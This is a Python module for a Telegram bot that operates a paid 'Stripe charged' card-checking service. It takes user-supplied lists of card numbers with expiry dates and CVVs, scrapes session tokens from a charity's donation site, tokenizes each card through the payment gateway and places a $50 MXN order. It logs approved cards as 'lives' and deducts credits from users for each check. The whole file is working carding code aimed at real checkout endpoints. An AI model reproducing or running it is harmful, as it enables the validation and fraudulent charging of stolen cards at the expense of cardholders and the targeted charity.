#!/usr/bin/env python3
from datetime import datetime
import json
import os
import queue
import re
import threading
import time
import uuid
import requests
from telebot.types import InlineKeyboardButton, InlineKeyboardMarkup

COSTO_SUCCESS_CHARGED = 5.0
COSTO_FAIL_CHARGED = 0.5
PAUSA_ENTRE_CHEQUEOS = 10

cola_tareas_charged = queue.Queue()
estado_charged = {
    "en_progreso": False,
    "detener": False,
    "total": 0,
    "procesados": 0,
    "exitosos": 0,
    "fallidos": 0,
    "lista_exitos": [],
    "lista_fallos": [],
    "usuario_actual": "Anónimo",
    "chat_id_actual": None,
    "user_id_actual": None,
}
estado_charged_lock = threading.Lock()


def formatear_saldo_charged(valor):
    if valor is None:
        return "0"
    val_float = round(float(valor), 2)
    return int(val_float) if val_float.is_integer() else val_float


def _parse_lr(source, left, right):
    try:
        start = source.index(left) + len(left)
        end = source.index(right, start)
        return source[start:end]
    except ValueError:
        return ""


def _parse_json_key(data, target_key):
    if isinstance(data, dict):
        if target_key in data:
            return data[target_key]
        for v in data.values():
            res = _parse_json_key(v, target_key)
            if res is not None:
                return res
    elif isinstance(data, list):
        for item in data:
            res = _parse_json_key(item, target_key)
            if res is not None:
                return res
    return None


def procesar_tarjeta_charged(linea_cc, lives_file, fail_file):
    try:
        cc_partes = linea_cc.split("|")
        cc = cc_partes[0]
        mm = int(cc_partes[1])
        yyyy = int(cc_partes[2])
        ccv = cc_partes[3]
    except (IndexError, ValueError):
        return False, "Formato incorrecto en la línea de tarjeta"

    session = requests.Session()

    try:
        # 1. #get_token
        r1 = session.get(
            "https://www.ecopil.org/_api/v1/access-tokens",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*",
            },
            timeout=20,
        )
        tokencart = _parse_lr(r1.text, '"intId":-666,"accessToken":"', '"},"')
        tokee4444 = _parse_lr(r1.text, '"intId":27,"accessToken":"', '"},"')

        # 2. #GET_TOKEN_FINAL
        r2 = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts/8b68ca0b-0467-4859-9d7a-4911045c239c/calculate",
            data='{"cartId":"8b68ca0b-0467-4859-9d7a-4911045c239c"}',
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Consistent": "sQrSaQAAAaIegHVb.7cb3358e:5",
                "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.CalculateCart,entity=wix.ecom.v2.cart",
                "Authorization": tokee4444,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i",
            },
            timeout=20,
        )
        try:
            price_verification_token = _parse_json_key(r2.json(), "priceVerificationToken") or ""
        except Exception:
            price_verification_token = ""

        # 3. #GEN_TOKEN_CC
        payload_r3 = f'{{"cvv":"{ccv}","creditCard":{{"number":"{cc}","expiration":{{"month":{mm},"year":{yyyy}}},"additionalInformation":{{"holderName":"juan perez lopez"}},"billingAddress":{{}}}}}}'
        r3 = session.post(
            "https://cashier-pci.wixapps.net/_api/payment-gateway-web/tokenize/v2/tokens",
            data=payload_r3,
            headers={
                "Host": "cashier-pci.wixapps.net",
                "X-Wix-Brand": "wix",
                "Sec-Ch-Ua-Platform": '"Windows"',
                "Authorization": tokee4444,
                "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
                "Sec-Ch-Ua-Mobile": "?0",
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": "https://cashier-pci.wixapps.net",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://cashier-pci.wixapps.net/card-form?locale=es&providerId=com.stripe&parentOrigin=https%3A%2F%2Fwww.ecopil.org&msid=390faaee-dafd-48eb-a4bc-38baeef05eb0&visitorId=f185bf8d-ff34-4f1b-b0ef-5e035180e55f&siteOwnerId=0a044b16-e087-4261-a5d3-460a61680769",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i",
                "Connection": "keep-alive",
            },
            timeout=20,
        )

        if (
            '{"message":"Unexpected Payments exception","details":{}}' in r3.text
            or '{"message":"Could not parse JSON","details":{}}' in r3.text
        ):
            msg_fail = "Unexpected Payments exception / Could not parse JSON"
            with open(fail_file, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_fail}\n")
            return False, msg_fail

        if '{"token":{"token":"' not in r3.text:
            msg_fail = r3.text[:120] if r3.text else "Error al tokenizar tarjeta"
            with open(fail_file, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_fail}\n")
            return False, msg_fail

        token = _parse_lr(r3.text, '{"token":{"token":"', '","')

        # 4. #idd2 & #get_visitor_id
        idd2 = str(uuid.uuid4())
        r4 = session.get(
            f"https://www.ecopil.org/_api/v1/access-tokens?cacheBust={idd2}",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*",
            },
            timeout=20,
        )
        try:
            visitor_id2 = _parse_json_key(r4.json(), "visitorId") or ""
        except Exception:
            visitor_id2 = ""

        # 5. #GET_NAME
        r5 = session.get(
            "https://randomuser.me/api/?nat=es",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*",
            },
            timeout=20,
        )
        try:
            _ = r5.json()
        except Exception:
            pass

        # 6. #TOKEN_V2
        payload_r6 = f'{{"details":{{"paymentMethod":"creditCard","billingAddress":{{}},"redirectTarget":"EMBEDDED","installments":1,"card":{{"numberToken":"{token}","securityCodeToken":"{token}","holderName":"edgar lopez","expiryMonth":{mm},"expiryYear":{yyyy}}},"buyerInfo":{{"buyerId":"{visitor_id2}","buyerLanguage":"es"}},"clientInfo":{{"deviceFingerprint":"1fffc3f1c05eca4eb6255ae6ff1d3873"}}}}}}'
        r6 = session.post(
            "https://www.ecopil.org/_api/payment-services-web/payments/v2/payment-details",
            data=payload_r6,
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Brand": "wix",
                "Sec-Ch-Ua-Platform": '"Windows"',
                "Authorization": tokee4444,
                "X-Xsrf-Token": "1795808007|b3EcUGuubvvB",
                "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
                "Sec-Ch-Ua-Mobile": "?0",
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%2257b37c76-d128-476c-9949-f375e9a198d1%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/checkout?checkoutId=d3ee52e4-2725-4979-9674-d475eadaaf52&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i",
            },
            timeout=20,
        )
        try:
            details_id = _parse_json_key(r6.json(), "detailsId") or ""
        except Exception:
            details_id = ""

        # 7. #CARRO_TOKEN
        payload_r7 = '{"cart":{"settings":{"lockGiftCard":true,"lockCouponCode":true},"source":{"channelType":"OTHER_PLATFORM"}},"catalogItems":[{"catalogReference":{"appId":"333b456e-dd48-4d6b-b32b-9fd48d74e163","catalogItemId":"2c882aa1-c6c2-4e62-b524-c300209c357f","options":{"amount":50,"frequency":"ONE_TIME"}},"quantity":1}]}'
        r7 = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts",
            data=payload_r7,
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Brand": "wix",
                "Authorization": tokencart,
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%224d432572-9526-4dab-b1e7-b4f017dd0b50%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "X-Wix-Linguist": "es|es-mx|true|390faaee-dafd-48eb-a4bc-38baeef05eb0",
                "Content-Type": "application/json",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.395ab825.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i",
            },
            timeout=20,
        )
        carrotok = _parse_lr(r7.text, '{"id":"', '","createdDate"')

        # 8. #TESTEAR_CC
        payload_r8 = f'{{"cartId":"{carrotok}","priceVerificationToken":"{price_verification_token}","paymentToken":"{details_id}","redirectUrls":{{"errorUrl":"https://www.eorg/checkout?checkoutId={carrotok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=error","cancelUrl":"https://www.ecopil.org/checkout?checkoutId={carrotok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=cancel","successUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f","pendingUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f"}},"savePaymentMethod":false,"delayCapture":false}}'
        r8 = session.post(
            f"https://www.ecopil.org/_api/cart-v2/v2/carts/{carrotok}/place-order",
            data=payload_r8,
            headers={
                "Host": "www.ecopil.org",
                "X-Time-Budget": "30000",
                "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.PlaceOrder,entity=wix.ecom.v2.cart",
                "Authorization": tokee4444,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i",
            },
            timeout=30,
        )

        description = None
        completed = None
        try:
            r8_json = r8.json()
            description = _parse_json_key(r8_json, "description")
            completed = _parse_json_key(r8_json, "completed")
        except Exception:
            pass

        if 'description":"Invalid payment status: DECLINED"' in r8.text:
            msg_res = str(description) if description else "Invalid payment status: DECLINED"
            with open(fail_file, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_res}\n")
            return False, msg_res

        if '"completed":true}' in r8.text or "paymentResponseToken" in r8.text:
            msg_res = f"completed={completed}" if completed is not None else "Approved (paymentResponseToken)"
            if description:
                msg_res += f" | {description}"
            with open(lives_file, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_res}\n")
            return True, msg_res

        msg_res = str(description) if description else (r8.text[:120] if r8.text else "Declined / Respuesta desconocida")
        with open(fail_file, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {msg_res}\n")
        return False, msg_res

    except Exception as e:
        err_msg = f"Error en petición: {e}"
        with open(fail_file, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {err_msg}\n")
        return False, err_msg


def _notificar_resultado_charged(bot, chat_id, exito, linea_cc, mensaje_detectado):
    if not chat_id:
        return
    if exito:
        mensaje = (
            f"⚡ <b>GATE: STRIPE CHARGED</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"STATUS: <b>SUCCESS✅</b>\n"
            f"💳 <code>{linea_cc}</code>\n"
            f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
            f"💵 <b>Cargo:</b> Se realizó un cargo exitoso de <b>$50 MXN</b> ✅\n"
            f"💎 <b>Costo:</b> -{formatear_saldo_charged(COSTO_SUCCESS_CHARGED)} créditos\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"👑 <b>Creador:</b> @juanper33z"
        )
    else:
        mensaje = (
            f"⚡ <b>GATE: STRIPE CHARGED</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"STATUS: <b>FAIL❌</b>\n"
            f"💳 <code>{linea_cc}</code>\n"
            f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
            f"🚫 <b>Estado de cargo:</b> El cargo de <b>$50 MXN</b> no se pudo procesar ❌\n"
            f"💎 <b>Costo:</b> -{COSTO_FAIL_CHARGED} créditos\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"👑 <b>Propietario:</b> @juanper33z"
        )
    try:
        bot.send_message(chat_id, mensaje, parse_mode="HTML")
    except Exception:
        pass


def _generar_resumen_charged(saldo_actual):
    return (
        "📊 <b>RESUMEN DEL PROCESO — STRIPE CHARGED</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📦 <b>Total procesadas:</b> <code>{estado_charged['procesados']}/{estado_charged['total']}</code>\n"
        f"✅ <b>SUCCESS ($50 MXN):</b> <code>{estado_charged['exitosos']}</code>\n"
        f"❌ <b>FAIL:</b> <code>{estado_charged['fallidos']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"💰 <b>Saldo disponible:</b> <code>{formatear_saldo_charged(saldo_actual)}</code> créditos\n"
        f"👑 <b>Creador:</b> @juanper33z\n"
    )


def _generar_informe_propietario_charged(saldo_usuario):
    informe = "🏁 <b>REPORTE DE LOTE — STRIPE CHARGED</b>\n"
    informe += f"👤 <b>Usuario:</b> @{estado_charged['usuario_actual']} (<code>{estado_charged['user_id_actual']}</code>)\n"
    informe += f"💰 <b>Saldo restante:</b> {formatear_saldo_charged(saldo_usuario)} cr.\n"
    informe += f"📊 <b>Totales:</b> {estado_charged['procesados']}/{estado_charged['total']} (✅ {estado_charged['exitosos']} | ❌ {estado_charged['fallidos']})\n\n"
    informe += "🟢 <b>ÉXITOS (LIVES - CARGO $50 MXN):</b>\n"
    if estado_charged["lista_exitos"]:
        for item in estado_charged["lista_exitos"]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
    else:
        informe += "<i>Ninguna tarjeta aprobada.</i>\n"
    informe += "\n🔴 <b>FALLOS (FAILS):</b>\n"
    if estado_charged["lista_fallos"]:
        for item in estado_charged["lista_fallos"][:25]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
        if len(estado_charged["lista_fallos"]) > 25:
            informe += f"<i>...y {len(estado_charged['lista_fallos']) - 25} fallos más.</i>\n"
    else:
        informe += "<i>Sin fallos registrados.</i>\n"
    return informe


def worker_charged(bot, obtener_saldo_fn, cobrar_fn, notificar_prop_fn, notificar_espera_fn, lives_file, fail_file):
    while True:
        if estado_charged["detener"]:
            time.sleep(0.5)
            continue

        if cola_tareas_charged.empty():
            time.sleep(1)
            continue

        tarea = cola_tareas_charged.get()
        try:
            chat_id = tarea.get("chat_id")
            user_id = tarea.get("user_id")
            linea_cc = tarea.get("linea_cc")

            if user_id:
                saldo_actual = obtener_saldo_fn(user_id)
                minimo_req = max(COSTO_SUCCESS_CHARGED, COSTO_FAIL_CHARGED)
                if saldo_actual is None or float(saldo_actual) < minimo_req:
                    with estado_charged_lock:
                        estado_charged["en_progreso"] = False
                    bot.send_message(
                        chat_id,
                        f"⛔ <b>Proceso detenido por saldo insuficiente</b>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"💰 <b>Saldo actual:</b> <code>{formatear_saldo_charged(saldo_actual)}</code> créditos\n"
                        f"⚠️ <b>Mínimo necesario:</b> <code>{formatear_saldo_charged(minimo_req)}</code> créditos\n"
                        f"👑 Contacta a @juanper33z para recargar.",
                        parse_mode="HTML",
                    )
                    break

            exito, mensaje_resultado = procesar_tarjeta_charged(linea_cc, lives_file, fail_file)

            if user_id:
                costo = COSTO_SUCCESS_CHARGED if exito else COSTO_FAIL_CHARGED
                cobrar_fn(user_id, costo)

            with estado_charged_lock:
                estado_charged["procesados"] += 1
                if exito:
                    estado_charged["exitosos"] += 1
                    estado_charged["lista_exitos"].append({"cc": linea_cc, "msg": mensaje_resultado})
                else:
                    estado_charged["fallidos"] += 1
                    estado_charged["lista_fallos"].append({"cc": linea_cc, "msg": mensaje_resultado})

            _notificar_resultado_charged(bot, chat_id, exito, linea_cc, mensaje_resultado)

            with estado_charged_lock:
                if estado_charged["procesados"] >= estado_charged["total"] or estado_charged["detener"]:
                    estado_charged["en_progreso"] = False
                    if estado_charged["procesados"] >= estado_charged["total"]:
                        saldo_post = obtener_saldo_fn(user_id) if user_id else "N/A"
                        bot.send_message(
                            chat_id,
                            "🏁 <b>¡Proceso completado con éxito!</b>\n\n" + _generar_resumen_charged(saldo_post),
                            parse_mode="HTML",
                        )
                        notificar_prop_fn(_generar_informe_propietario_charged(saldo_post))
                        notificar_espera_fn()

        except Exception as e:
            print(f"Error en worker STRIPE CHARGED: {e}")
        finally:
            cola_tareas_charged.task_done()

        time.sleep(PAUSA_ENTRE_CHEQUEOS)


def solicitar_datos_charged(bot, chat_id, user_id, obtener_saldo_fn, any_en_progreso_fn, on_lote_recibido):
    saldo = obtener_saldo_fn(user_id)
    if saldo is None:
        bot.send_message(chat_id, "❌ No estás registrado. Escribe /start primero.")
        return

    minimo_necesario = max(COSTO_SUCCESS_CHARGED, COSTO_FAIL_CHARGED)
    if float(saldo) < minimo_necesario:
        bot.send_message(
            chat_id,
            f"⛔ <b>Saldo insuficiente para iniciar</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💳 <b>Tu saldo actual:</b> <code>{formatear_saldo_charged(saldo)}</code> créditos\n"
            f"⚠️ <b>Mínimo requerido:</b> <code>{formatear_saldo_charged(minimo_necesario)}</code> créditos\n\n"
            f"💬 Contacta a @juanper33z para recargar tus créditos.",
            parse_mode="HTML",
        )
        return

    if any_en_progreso_fn():
        markup_aviso = InlineKeyboardMarkup()
        markup_aviso.add(InlineKeyboardButton("🔔 Avisarme cuando esté libre", callback_data="btn_avisar"))
        bot.send_message(
            chat_id,
            "⚠️ <b>Gate Ocupado</b>\nYa hay un lote procesándose en este momento. ¿Deseas recibir una alerta en cuanto quede libre?",
            reply_markup=markup_aviso,
            parse_mode="HTML",
        )
        return

    msg = bot.send_message(
        chat_id,
        f"⚡ <b>GATE: STRIPE CHARGED ($50 MXN)</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"💳 <b>Saldo disponible:</b> <code>{formatear_saldo_charged(saldo)}</code> créditos\n"
        f"✅ <b>Costo por SUCCESS:</b> <code>{formatear_saldo_charged(COSTO_SUCCESS_CHARGED)}</code> créditos\n"
        f"❌ <b>Costo por FAIL:</b> <code>{COSTO_FAIL_CHARGED}</code> créditos\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        "📥 Envía tus tarjetas en formato <code>CC|MM|AAAA|CVV</code> o sube un archivo <code>.txt</code>:\n"
        "<i>(Si tu lista está desordenada, puedes limpiarla con @filtro_carbon_bot)</i>",
        parse_mode="HTML",
    )
    bot.register_next_step_handler(msg, on_lote_recibido)


def encolar_lote_charged(bot, message, tarjetas_validas, notificar_prop_fn):
    chat_id = message.chat.id
    user_id = message.from_user.id
    username = message.from_user.username or "Anonimo"

    while not cola_tareas_charged.empty():
        try:
            cola_tareas_charged.get_nowait()
            cola_tareas_charged.task_done()
        except queue.Empty:
            break

    with estado_charged_lock:
        estado_charged["en_progreso"] = True
        estado_charged["detener"] = False
        estado_charged["total"] = len(tarjetas_validas)
        estado_charged["procesados"] = 0
        estado_charged["exitosos"] = 0
        estado_charged["fallidos"] = 0
        estado_charged["lista_exitos"] = []
        estado_charged["lista_fallos"] = []
        estado_charged["usuario_actual"] = username
        estado_charged["chat_id_actual"] = chat_id
        estado_charged["user_id_actual"] = user_id

    for linea_cc in tarjetas_validas:
        cola_tareas_charged.put({
            "linea_cc": linea_cc,
            "chat_id": chat_id,
            "user_id": user_id,
        })

    bot.send_message(
        chat_id,
        f"🚀 <b>Lote aceptado en STRIPE CHARGED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📦 <b>Tarjetas en cola:</b> <code>{len(tarjetas_validas)}</code>\n"
        f"💵 <b>Monto de prueba:</b> <code>$50 MXN</code>\n"
        f"👑 <b>By:</b> @juanper33z",
        parse_mode="HTML",
    )

    notificar_prop_fn(
        f"🚀 <b>NUEVO CHEQUEO INICIADO (STRIPE CHARGED)</b>\n"
        f"• <b>Usuario:</b> @{username} (<code>{user_id}</code>)\n"
        f"• <b>Total de CCs:</b> {len(tarjetas_validas)}"
    )


def detener_charged(bot, message, notificar_prop_fn, notificar_espera_fn):
    user_id = message.from_user.id
    chat_id = message.chat.id
    with estado_charged_lock:
        if not estado_charged["en_progreso"]:
            return False
        estado_charged["detener"] = True
        estado_charged["en_progreso"] = False

    while not cola_tareas_charged.empty():
        try:
            cola_tareas_charged.get_nowait()
            cola_tareas_charged.task_done()
        except queue.Empty:
            break

    bot.send_message(chat_id, "🛑 <b>El proceso STRIPE CHARGED ha sido detenido por el usuario.</b>", parse_mode="HTML")
    notificar_prop_fn(f"🛑 <b>Proceso STRIPE CHARGED detenido manualmente</b> por @{message.from_user.username or 'Anonimo'}")
    notificar_espera_fn()
    return True